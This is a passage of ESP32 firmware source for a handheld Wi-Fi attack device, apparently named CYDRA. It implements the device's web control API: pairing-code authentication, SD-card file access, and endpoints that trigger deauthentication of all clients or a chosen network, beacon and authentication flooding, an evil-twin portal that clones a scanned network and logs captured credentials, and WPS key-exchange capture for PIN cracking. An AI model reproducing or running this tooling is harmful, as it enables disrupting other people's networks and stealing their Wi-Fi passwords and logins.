 const k={ArrowRight:0,ArrowLeft:1,ArrowDown:2,ArrowUp:3}[e.key];
 if(k!==undefined){e.preventDefault();dir(k)}
});
$$('.modal').forEach(m=>m.addEventListener('click',e=>{if(e.target!==m)return;if(m.id==='confirmModal')closeConfirm(0);else if(m.id==='pairModal')closePair(null);else if(m.id==='passModal')closePass(null)}));
$('#br').addEventListener('input',e=>T('#brVal',e.target.value));$('#br').addEventListener('change',e=>applyBright(e.target.value));
setPairChip();showBright(brLast||140);renderSel();
if(!K){setLink(0,'pair');openPair('Enter the 4-digit code shown on the device WEB CTRL screen.')}
poll();setInterval(poll,1200);
(async()=>{try{wpsList(await j('/api/wps?list=1'))}catch(e){}})();
</script></body></html>
)HTML";

// --------------------------------------------------------------------------
// dashboard endpoints
// --------------------------------------------------------------------------
// The AP being up is not authorisation: anyone in radio range can reach the
// dashboard, so control and private data need the code shown on the panel.
bool pairOk() {
  struct Entry { uint32_t ip = 0; uint8_t fails = 0, level = 0; uint32_t lockedUntil = 0; };
  static Entry tab[8];
  if (gPairCode.length() == 0) return false;
  String k = server.arg("k");
  if (k.length() == 0) k = server.header("X-Pair");
  if (k.length() == gPairCode.length()) {
    uint8_t diff = 0;
    for (size_t i = 0; i < k.length(); i++)
      diff |= (uint8_t)(k[i] ^ gPairCode[i]);
    if (diff == 0) {
      uint32_t ip = (uint32_t)server.client().remoteIP();
      for (auto &e : tab)
        if (e.ip == ip) { e.fails = e.level = 0; e.lockedUntil = 0; }
      return true;
    }
  }
  if (!k.length()) return false;
  uint32_t ip = (uint32_t)server.client().remoteIP();
  uint32_t now = millis();
  Entry *st = nullptr;
  for (auto &e : tab) if (e.ip == ip) { st = &e; break; }
  if (!st) for (auto &e : tab) if (e.ip == 0) { e.ip = ip; st = &e; break; }
  if (!st) {
    for (auto &e : tab)
      if (e.lockedUntil == 0 || (int32_t)(now - e.lockedUntil) >= 0) {
        e = Entry{};
        e.ip = ip;
        st = &e;
        break;
      }
  }
  if (!st) return false;
  if (st->lockedUntil && (int32_t)(now - st->lockedUntil) < 0) return false;
  st->lockedUntil = 0;
  if (++st->fails >= 8) {
    st->fails = 0;
    if (st->level < 6) st->level++;
    uint32_t secs = 30UL << (st->level - 1);
    if (secs > 900) secs = 900;
    st->lockedUntil = now + secs * 1000UL;
  }
  return false;
}

void sdSendRaw(File &f, const String &rel) {
  size_t sz = f.size();
  server.setContentLength(sz);
  server.sendHeader("Content-Disposition",
                    "attachment; filename=\"" + sdAsciiFilename(rel) + "\"");
  server.sendHeader("X-SD-Size", String((uint32_t)sz));
  server.send(200, "application/octet-stream", "");
  static uint8_t buf[1024];
  size_t sent = 0;
  WiFiClient cl = server.client();
  cl.setTimeout(2);  // bound a stalled/slow reader instead of hanging the loop
  while (sent < sz && cl.connected()) {
    size_t want = sz - sent > sizeof(buf) ? sizeof(buf) : (sz - sent);
    size_t n = f.read(buf, (uint32_t)want);
    if (!n) break;
    size_t off = 0;
    while (off < n) {
      size_t w = cl.write(buf + off, n - off);
      if (!w) { off = n; sent = sz; break; }  // abort on write timeout
      off += w;
    }
    if (sent >= sz) break;
    sent += n;
    yield();
  }
  f.close();
}

void beginApi() {
  // WebServer::on() appends handlers and stop() never clears them; a second
  // beginApi() would double-register every route.
  static bool apiBegun = false;
  if (apiBegun) return;
  apiBegun = true;
  static const char *pk[] = {"X-Pair"};
  server.collectHeaders(pk, 1);
  server.on("/", HTTP_GET, []() {
    server.sendHeader("Cache-Control", "no-store");
    server.sendHeader("X-Content-Type-Options", "nosniff");
    server.sendHeader("Referrer-Policy", "no-referrer");
    server.send_P(200, "text/html", DASH);
  });

  server.on("/api/pair", HTTP_GET, []() {
    bool ok = pairOk();
    server.send(ok ? 200 : 403, "application/json",
                ok ? "{\"ok\":true}" : "{\"ok\":false}");
  });

  server.on("/api/status", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String j = "{";
    j.reserve(1024);
    const char *mode = gPortalOn ? "portal"
                       : gMode == M_DEAUTH_ALL ? "deauth-all"
                       : gMode == M_DEAUTH_AP ? "deauth-ap"
                       : gMode == M_BEACON ? "beacon"
                       : gMode == M_AUTH ? "auth-load"
                       : gMode == M_PROBE_LOAD ? "probe-load"
                       : gMode == M_RECON_PROBE ? "probe-sniff"
                       : gMode == M_RECON_CHAN ? "channel-map"
                       : gMode == M_RECON_IDS ? "deauth-ids" : "idle";
    j += "\"mode\":\"" + String(mode) + "\",";
    j += "\"msg\":\"" + jsonEscape(gMsg) + "\",";
    j += "\"sent\":" + String(gSent) + ",";
    j += "\"ch\":" + String(gHop) + ",";
    j += "\"probes\":" + String(gProbes) + ",";
    j += "\"deauth\":" + String(gDeauthFrames) + ",";
    j += "\"disassoc\":" + String(gDisassocFrames) + ",";
    j += "\"chan\":[";
    for (int i = 1; i <= 13; i++) {
      if (i > 1) j += ",";
      j += String(gChFrames[i]);
    }
    j += "],";
    j += "\"portal\":\"" + jsonEscape(gPortalSsid) + "\",";
    j += "\"portalAuth\":\"" + String(gPortalWpa2 ? "wpa2" : "open") + "\",";
    j += "\"hits\":" + String(gPortalHits) + ",";
    j += "\"pJoin\":" + String(gPortalStaCount) + ",";
    j += "\"pSeen\":" + String(gPortalSeenCount) + ",";
    j += "\"pVis\":" + String(gVisitorCount) + ",";
    j += "\"pCap\":" + String(gPortalHits) + ",";
    j += "\"pKick\":" + String((unsigned long)gPortalKicks) + ",";
    j += "\"pKickOn\":" + String(gPortalKick ? "true" : "false") + ",";
    j += "\"pLast\":" + String(gLastKick ? (long)((millis() - gLastKick) / 1000) : -1L) + ",";
    j += "\"dev\":[";
    static const char *osName[] = {"?", "android", "ios", "windows", "mac",
                                   "linux"};
    for (int i = 0; i < gVisitorCount; i++) {
      if (i) j += ",";
      char ip[20];
      snprintf(ip, sizeof(ip), "%u.%u.%u.%u",
               (unsigned)(gVisitors[i].ip >> 24) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 16) & 0xFF,
               (unsigned)(gVisitors[i].ip >> 8) & 0xFF,
               (unsigned)gVisitors[i].ip & 0xFF);
      j += "{\"ip\":\"" + String(ip) + "\",\"os\":\"" +
           String(osName[gVisitors[i].os < 6 ? gVisitors[i].os : 0]) + "\"}";
    }
    j += "],";
    j += "\"pt\":\"" + String(gPt == PT_RUN ? "running" : gPt == PT_DONE ? "done" : "idle") +
         " " + String(gPtTried) + "/" + String(gPtOk) + "\",";
    j += "\"ptskip\":" + String(gPtSkip) + ",";
    j += "\"ptlog\":\"" + jsonEscape(gPtLog) + "\",";
    j += "\"wps\":\"" + String(gWpsState == WPS_SCAN ? "scanning" : gWpsState == WPS_RUN ? "capturing" : gWpsState == WPS_DONE ? "done " + String(wpsCount()) : "off") + "\",";
    uint8_t wpsMsg;
    char pke[65], pkr[65], en[65], rn[65];
    portENTER_CRITICAL(&gWpsMux);
    wpsMsg = gWpsMsg;
    memcpy(pke, gPkeHex, 64); pke[64] = 0;
    memcpy(pkr, gPkrHex, 64); pkr[64] = 0;
    memcpy(en, gEnHex, 64); en[64] = 0;
    memcpy(rn, gRnHex, 64); rn[64] = 0;
    portEXIT_CRITICAL(&gWpsMux);
    j += "\"wpslog\":\"" + jsonEscape(String("M:") + String(wpsMsg, BIN) + "\n" + "PKE:" + String(pke) + "\nPKR:" + String(pkr) + "\nEN:" + String(en) + "\nRN:" + String(rn)) + "\",";
    j += "\"pwlen\":" + String(readWebPass().length());
    j += ",\"ver\":\"" CYDRA_VERSION "\"";
    j += ",\"fx\":" + String(gFx);
    j += ",\"apDown\":" + String(gControlApDown ? "true" : "false");
    j += ",\"up\":" + String((uint32_t)(millis() / 1000));
    j += "}";
    server.send(200, "application/json", j);
  });

  server.on("/api/scan", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("start") && gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running - stop it first\"}");
      return;
    }
    if (server.hasArg("start") && gScanPending) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"scan already running\"}");
      return;
    }
    if (server.hasArg("start")) {
      if (gMode != M_IDLE || gPt != PT_OFF || gWpsState == WPS_SCAN ||
          gWpsState == WPS_RUN)
        gCtlReq = 2;  // deferred stop before the reply is flushed
      gScanCount = 0;
      gScanErr = "";
      WiFi.scanDelete();
      // Reply at once; tick() runs the blocking scan and the page polls
      // /api/scan?list=1 (10 x 800 ms window).
      gScanPending = true;
    } else if (!gScanPending && gScanErr.length()) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"" + jsonEscape(gScanErr) + "\"}");
      return;
    }
    String j = "[";
    for (int i = 0; i < gScanCount; i++) {
      if (i) j += ",";
      j += "{\"s\":\"" + jsonEscape(String(gScan[i].ssid)) + "\",";
      j += "\"c\":" + String(gScan[i].ch) + ",";
      j += "\"r\":" + String(gScan[i].rssi) + ",";
      j += "\"o\":" + String(gScan[i].open ? "true" : "false") + "}";
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/deauth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    if (server.hasArg("all")) {
      if (server.arg("all") != "1") {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"use all=1 or i=N\"}");
        return;
      }
      gDeauthReqIdx = -1;
      gDeauthAllReq = true;  // deferred until after this reply is flushed
    } else if (server.hasArg("i")) {
      int i = -1;
      if (!parseUIntArg(server.arg("i"), i) || i < 0 || i >= gScanCount) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"scan and pick a network first\"}");
        return;
      }
      gDeauthAllReq = false;
      gDeauthReqIdx = i;
    } else {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use all=1 or i=N\"}");
      return;
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/beacon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!server.hasArg("on") || (server.arg("on") != "0" && server.arg("on") != "1")) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use on=1 or on=0\"}");
      return;
    }
    bool on = server.arg("on") == "1";
    if (on) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      // Tear down/retune in the control loop after this reply has flushed.
      gBeaconReq = 1;
    } else if (gPortalOn) {
      // Only /api/portal?on=0 or /api/stop may tear down a running portal.
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    } else {
      // Deferred stop so the radio is not retuned under the HTTP response.
      gBeaconReq = 2;
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/auth", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    gAuthReq = true;  // deferred until after this reply is flushed
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/probeload", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    gProbeReq = true;  // deferred until after this reply is flushed
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/recon", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    String m = server.arg("m");
    if (m == "probe") gReconReq = (uint8_t)M_RECON_PROBE;
    else if (m == "chan") gReconReq = (uint8_t)M_RECON_CHAN;
    else if (m == "ids") gReconReq = (uint8_t)M_RECON_IDS;
    else {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use m=probe|chan|ids\"}");
      return;
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/stop", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    gPortalReq = false;
    gPortalReqKey = "";
    gBeaconReq = 0;
    gDeauthAllReq = false;
    gDeauthReqIdx = -1;
    gAuthReq = false;
    gProbeReq = false;
    gReconReq = 0;
    gWpsReq = 0;
    gWpsReqIdx = 0;
    gCtlReq = 0;
    if (gPortalOn) {
      // Flush the reply before the control loop tears the clone AP down.
      gPortalStopReq = true;
    } else {
      gPortalStopReq = false;
      gCtlReq = 1;
    }
    gMsg = "stopped";
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/portal", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!server.hasArg("on") || (server.arg("on") != "0" && server.arg("on") != "1")) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"use on=1 or on=0\"}");
      return;
    }
    bool on = server.arg("on") == "1";
    bool ok = true;
    if (on) {
      int i = -1, twin = 0;
      if (!parseUIntArg(server.arg("i"), i) || i < 0 || i >= gScanCount) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"scan and pick a network first\"}");
        return;
      }
      if (String(gScan[i].ssid) == "(hidden)") {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"hidden SSID can't be cloned\"}");
        return;
      }
      if (server.hasArg("t") && !parseUIntArg(server.arg("t"), twin)) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"invalid twin\"}");
        return;
      }
      twin = (twin < 0 || twin > 4) ? 0 : twin;
      String pkey;
      if (server.hasArg("key")) pkey = server.arg("key");
      if (twin == 4) {
        // portalStart auto-selects WPA2 when a typed/saved key is valid and
        // falls back to the open full clone otherwise.
        if (pkey.length() && !validWpa2Key(pkey)) {
          server.send(200, "application/json",
                      "{\"ok\":false,\"err\":\"WPA2 key must be 8-63 printable characters\"}");
          return;
        }
      } else {
        pkey = "";  // only style 4 takes a manual passphrase
      }
      // Reply over the current AP first; the control loop flushes the answer
      // and then starts the clone so the dashboard is not cut off mid-request.
      gPortalStopReq = false;
      gPortalReqIdx = i;
      gPortalReqTwin = twin;
      gPortalReqKey = pkey;
      gPortalReq = true;
    } else {
      gPortalReq = false;
      gPortalReqKey = "";
      // Only a running clone has anything to tear down; never stop other modes.
      gPortalStopReq = gPortalOn;
    }
    server.send(200, "application/json",
                ok ? "{\"ok\":true}"
                   : "{\"ok\":false,\"err\":\"" + jsonEscape(gMsg) + "\"}");
  });

  server.on("/api/passtest", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (gPortalOn) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
      return;
    }
    if (server.arg("clear") == "1") {
      gCtlReq = 4;  // deferred so the STA teardown waits for the reply
    } else {
      gCtlReq = 3;  // deferred so WIFI_AP_STA waits for the reply
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/wps", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (server.hasArg("scan")) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      gWpsReq = 1;
      gWpsReqIdx = 0;
      server.send(200, "application/json", "{\"ok\":true}");
    } else if (server.hasArg("start")) {
      if (gPortalOn) {
        server.send(200, "application/json", "{\"ok\":false,\"err\":\"portal running\"}");
        return;
      }
      int idx = -1;
      if (!parseUIntArg(server.arg("start"), idx) || idx < 0 || idx >= wpsCount()) {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"no such wps network\"}");
      } else {
        gWpsReq = 2;
        gWpsReqIdx = idx;
        server.send(200, "application/json", "{\"ok\":true}");
      }
    } else if (server.hasArg("stop")) {
      if (gWpsState == WPS_RUN || gWpsState == WPS_SCAN) {
        gWpsReq = 3;
        gWpsReqIdx = 0;
        server.send(200, "application/json", "{\"ok\":true}");
      } else {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"not capturing\"}");
      }
    } else {
      String j = "[";
      int n = wpsCount();
      bool first = true;
      for (int i = 0; i < n; i++) {
        WpsAp w;
        if (!wpsGet(i, w)) continue;
        if (strcmp(w.ssid, "(hidden)") == 0) continue;
        if (!first) j += ",";
        first = false;
        j += "{\"i\":" + String(i) + ",\"s\":\"" + jsonEscape(String(w.ssid)) + "\",\"c\":" +
             String(w.ch) + ",\"r\":" + String(w.rssi) + ",\"f\":" +
             String(w.flags) + "}";
      }
      j += "]";
      server.send(200, "application/json", j);
    }
  });

  server.on("/api/savedLogins", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.sendHeader("Cache-Control", "no-store");
    server.sendHeader("X-Content-Type-Options", "nosniff");
    server.sendHeader("Referrer-Policy", "no-referrer");
    if (server.arg("clear") == "1") {
      Preferences p;
      bool cleared = false;
      if (p.begin("cydsavedLogins", false)) {
        cleared = p.remove("log");
        p.end();
      }
      for (int i = 0; i < gVisitorCount; i++) gVisitors[i].done = false;
      gVisitorCount = 0;
      gPortalHits = 0;
      portalPendReset();
      wifi_tests::railClear();
      wifi_tests::ptCacheForgetHits();
      if (sdMount()) {
        if (!SD.remove("/cyd-log.txt") && !sdCardAlive()) sdUnmount();
      }
      server.send(200, "application/json",
                  cleared ? "{\"ok\":true,\"cleared\":true}"
                          : "{\"ok\":true,\"cleared\":false}");
      return;
    }
    String j = "[";
    Preferences p;
    if (p.begin("cydsavedLogins", true)) {
      String log = p.getString("log", "");
      p.end();
      int start = 0;
      bool first = true;
      while (start < (int)log.length()) {
        int nl = log.indexOf('\n', start);
        if (nl < 0) nl = log.length();
        String line = log.substring(start, nl);
        if (line.length()) {
          if (!first) j += ",";
          first = false;
          j += "\"" + jsonEscape(line) + "\"";
        }
        start = nl + 1;
      }
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/bright", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    int v = -1;
    if (!parseUIntArg(server.arg("v"), v) || v < 24 || v > 255) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"brightness must be 24-255\"}");
      return;
    }
    Preferences p;
    bool saved = false;
    if (p.begin("cydset", false)) {
      saved = p.putUChar("bright", (uint8_t)v) != 0;
      p.end();
    }
    if (!saved) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"save failed\"}");
      return;
    }
    if (gUi) gUi->setBrightness((uint8_t)v);
    server.send(200, "application/json", "{\"ok\":true}");
  });

  auto setHotspotPass = []() {
    if (!pairOk()) {
      server.send(403, "application/json", "{\"ok\":false}");
      return;
    }
    String v = server.hasArg("plain") ? server.arg("plain") : server.arg("v");
    v.trim();
    bool good = v.length() >= 8 && v.length() <= 10;
    for (size_t i = 0; good && i < v.length(); i++) {
      char c = v[i];
      if (c < 0x21 || c > 0x7e) good = false;
    }
    if (!good) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"8-10 printable characters, no spaces\"}");
      return;
    }
    Preferences p;
    bool ok = false;
    if (p.begin("cydweb", false)) {
      ok = p.putString("pass", v) == v.length();
      p.end();
    }
    server.send(200, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
  };
  server.on("/api/pass", HTTP_POST, setHotspotPass);

  server.on("/api/reboot", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.send(200, "application/json", "{\"ok\":true}");
    server.client().flush();
    delay(250);
    ESP.restart();
  });

  server.on("/api/fun", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String m = server.arg("m");
    if (m == "globe") gFx = 1;
    else if (m == "radar") gFx = 2;
    else if (m == "color") gFx = 3;
    else { gFx = 0; gFxRestore = true; }
    if (m.length()) gFxAng = 0;
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/sd", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.sendHeader("Cache-Control", "no-store");
    server.sendHeader("X-Content-Type-Options", "nosniff");
    server.sendHeader("Referrer-Policy", "no-referrer");
    String rel;
    if (!sdSanitizePath(server.arg("path"), rel, true)) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"bad path\"}");
      return;
    }
    if (!sdMount()) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"no card\",\"path\":\"\",\"parent\":null,"
                  "\"files\":[],\"free\":0,\"total\":0,\"more\":false}");
      return;
    }
    String full = rel.length() ? "/" + rel : "/";
    File dir = SD.open(full.c_str());
    if (!dir || !dir.isDirectory()) {
      if (dir) dir.close();
      if (!sdCardAlive()) {
        sdUnmount();
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"no card\",\"path\":\"\",\"parent\":null,"
                    "\"files\":[],\"free\":0,\"total\":0,\"more\":false}");
      } else {
        server.send(200, "application/json",
                    "{\"ok\":false,\"err\":\"folder not found\"}");
      }
      return;
    }
    std::vector<SdEnt> ents;
    ents.reserve(100);
    int total = 0;
    for (;;) {
      File f = dir.openNextFile();
      if (!f) break;
      String base = String(f.name());
      bool isDir = f.isDirectory();
      uint32_t sz = isDir ? 0 : (uint32_t)f.size();
      f.close();
      if (!base.length() || base[0] == '.') continue;
      total++;
      SdEnt e;
      e.name = rel.length() ? rel + "/" + base : base;
      e.size = sz;
      e.dir = isDir;
      auto it = ents.begin();
      while (it != ents.end() && !sdEntLess(e, *it)) ++it;
      if (ents.size() < 100) {
        ents.insert(it, e);
      } else if (it != ents.end()) {
        ents.insert(it, e);
        ents.pop_back();
      }
    }
    dir.close();
    uint64_t tot = (uint64_t)SD.totalBytes(), used = (uint64_t)SD.usedBytes();
    uint64_t fre = tot > used ? tot - used : 0;
    String j;
    j.reserve(256 + ents.size() * 48);
    j = "{\"ok\":true,\"path\":\"" + jsonEscape(rel) + "\",\"parent\":";
    if (rel.length() == 0) {
      j += "null";
    } else {
      int slash = rel.lastIndexOf('/');
      String par = slash < 0 ? String("") : rel.substring(0, slash);
      j += "\"" + jsonEscape(par) + "\"";
    }
    j += ",\"files\":[";
    for (size_t i = 0; i < ents.size(); i++) {
      if (i) j += ",";
      j += "{\"n\":\"" + jsonEscape(ents[i].name) + "\",\"d\":" +
           String(ents[i].dir ? "1" : "0") + ",\"s\":" + String(ents[i].size) + "}";
    }
    char tail[128];
    snprintf(tail, sizeof(tail), "],\"free\":%llu,\"total\":%llu,\"more\":%s}",
             (unsigned long long)fre, (unsigned long long)tot,
             total > 100 ? "true" : "false");
    j += tail;
    server.send(200, "application/json", j);
  });

  server.on("/api/sd/file", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.sendHeader("Cache-Control", "no-store");
    server.sendHeader("X-Content-Type-Options", "nosniff");
    server.sendHeader("Referrer-Policy", "no-referrer");
    String rel;
    if (!sdSanitizePath(server.arg("path"), rel, false)) {
      server.send(400, "text/plain", "bad path");
      return;
    }
    if (!sdMount()) { server.send(404, "text/plain", "no card"); return; }
    File f = SD.open(String("/" + rel).c_str(), FILE_READ);
    if (!f || f.isDirectory()) {
      if (f) f.close();
      if (!sdCardAlive()) { sdUnmount(); server.send(404, "text/plain", "no card"); }
      else server.send(404, "text/plain", "file not found");
      return;
    }
    if (server.arg("raw") == "1") { sdSendRaw(f, rel); return; }
    size_t sz = f.size();
    size_t headLen = sz > 4096 ? 4096 : sz;
    uint8_t *buf = (uint8_t *)malloc(headLen ? headLen : 1);
    if (!buf) {
      f.close();
      server.send(500, "text/plain", "out of memory");
      return;
    }
    size_t got = headLen ? f.read(buf, headLen) : 0;
    bool bin = false;
    for (size_t i = 0; i < got && !bin; i++)
      if (sdIsBinaryByte(buf[i])) bin = true;
    size_t tailLen = got;
    if (!bin && sz > 4096) {
      if (f.seek((uint32_t)(sz - 4096))) {
        tailLen = f.read(buf, 4096);
        for (size_t i = 0; i < tailLen && !bin; i++)
          if (sdIsBinaryByte(buf[i])) bin = true;
      } else {
        tailLen = 0;
      }
    }
    f.close();
    if (bin) {
      free(buf);
      server.sendHeader("X-SD-Binary", "1");
      server.sendHeader("X-SD-Size", String((uint32_t)sz));
      server.send(200, "text/plain; charset=utf-8",
                  "BINARY FILE " + String((uint32_t)sz) + " bytes - preview not shown");
      return;
    }
    size_t start = 0;
    if (sz > 4096) {
      size_t nl = 0;
      while (nl < tailLen && buf[nl] != '\n') nl++;
      if (nl < tailLen && nl + 1 < tailLen) start = nl + 1;
    }
    String out;
    if (tailLen > start) {
      out.reserve(tailLen - start);
      out.concat((const char *)(buf + start), (unsigned int)(tailLen - start));
    }
    free(buf);
    server.sendHeader("X-SD-Size", String((uint32_t)sz));
    server.sendHeader("X-SD-Tail", sz > 4096 ? "1" : "0");
    server.send(200, "text/plain; charset=utf-8", out);
  });

  server.on("/api/sd/raw", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.sendHeader("Cache-Control", "no-store");
    server.sendHeader("X-Content-Type-Options", "nosniff");
    server.sendHeader("Referrer-Policy", "no-referrer");
    String rel;
    if (!sdSanitizePath(server.arg("path"), rel, false)) {
      server.send(400, "text/plain", "bad path");
      return;
    }
    if (!sdMount()) { server.send(404, "text/plain", "no card"); return; }
    File f = SD.open(String("/" + rel).c_str(), FILE_READ);
    if (!f || f.isDirectory()) {
      if (f) f.close();
      if (!sdCardAlive()) { sdUnmount(); server.send(404, "text/plain", "no card"); }
      else server.send(404, "text/plain", "file not found");
      return;
    }
    sdSendRaw(f, rel);
  });

  auto saveLog = []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.sendHeader("Cache-Control", "no-store");
    if (!sdMount()) {
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"no card\"}");
      return;
    }
    File f = SD.open("/cyd-log.txt", FILE_APPEND);
    if (!f) {
      if (!sdCardAlive()) { sdUnmount(); server.send(200, "application/json", "{\"ok\":false,\"err\":\"no card\"}"); }
      else server.send(200, "application/json", "{\"ok\":false,\"err\":\"write failed\"}");
      return;
    }
    int count = 0;
    Preferences p;
    if (p.begin("cydsavedLogins", true)) {
      String log = p.getString("log", "");
      p.end();
      for (size_t i = 0; i < log.length(); i++)
        if (log[i] == '\n') count++;
    }
    char marker[192];
    int len = snprintf(marker, sizeof(marker),
                       "\n=== append %lu s ===\nfirmware %s\n"
                       "credentials on file: %d entries (not written to SD)\n",
                       (unsigned long)(millis() / 1000), CYDRA_VERSION, count);
    size_t wrote = 0;
    if (len > 0 && len < (int)sizeof(marker))
      wrote = f.write((const uint8_t *)marker, (size_t)len);
    bool wok = f.getWriteError() == 0;
    f.close();
    bool ok = len > 0 && len < (int)sizeof(marker) && wrote == (size_t)len && wok;
    if (!ok && !sdCardAlive()) {
      sdUnmount();
      server.send(200, "application/json", "{\"ok\":false,\"err\":\"no card\"}");
      return;
    }
    server.send(200, "application/json",
                ok ? "{\"ok\":true}" : "{\"ok\":false,\"err\":\"write failed\"}");
  };
  server.on("/api/save", HTTP_GET, saveLog);
  server.on("/api/save", HTTP_POST, saveLog);

  server.onNotFound([]() { server.send(404, "text/plain", "no"); });
}

}  // namespace

void sdReleased() {
  gSdOk = false;
}

// --------------------------------------------------------------------------
// control(): bring up the phone AP and run the panel until TAP/BOOT
// --------------------------------------------------------------------------
void control(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  gMode = M_IDLE;
  resetPortalRuntime();
  gPt = PT_OFF;
  gPtSkip = 0;
  portENTER_CRITICAL(&gWpsMux);
  gWpsCount = 0;
  portEXIT_CRITICAL(&gWpsMux);
  gWpsState = WPS_OFF;
  gSent = 0;
  gMsg = "idle";
  gFx = 0;
  gFxRestore = false;
  gUi = &ui;

  wifi_ps_type_t ctrlPrevSleep = WiFi.getSleep();
  bool ctrlPrevReconn = WiFi.getAutoReconnect();
  String pass = readWebPass();
  WiFi.mode(WIFI_AP);
  WiFi.setSleep(false);
  gControlCh = 6;
  esp_wifi_get_mac(WIFI_IF_AP, gDefaultApMac);
  gDefaultMacValid = true;
  bool ap = WiFi.softAP("CYDRA-CONTROL", pass.c_str(), gControlCh, 0, 8);
  if (!ap) {
    auto drawFail = [&]() {
      t.fillScreen(C_BG);
      ui.header("WEB CTRL", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("AP FAILED", 12, 60, 3);
      ui.footer("TAP = BACK");
    };
    drawFail();
    ui.screensaverReset();
    for (;;) {
      if (ui.screensaverTick()) {
        delay(8);
        continue;
      }
      if (ui.screensaverJustWoke()) {
        ui.waitRelease(1500);
        ui.touch().clearLatch();
        drawFail();
        continue;
      }
      if (ui.exitRequested(true)) break;
      delay(10);
    }
    ui.waitRelease(400);
    gApOn = false;
    gPairCode = "";
    gUi = nullptr;
    gMode = M_IDLE;
    resetPortalRuntime();
    gFx = 0;
    gFxRestore = false;
    gControlApDown = true;
    WiFi.mode(WIFI_OFF);
    WiFi.setSleep(ctrlPrevSleep);
    WiFi.setAutoReconnect(ctrlPrevReconn);
    waitBootRelease(1500);
    return;
  }

  gApOn = true;
  gControlApDown = false;
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  syncHop();
  gPairCode = String(1000 + (esp_random() % 9000));
  beginApi();
  server.begin();   // every control() visit reopens the listener

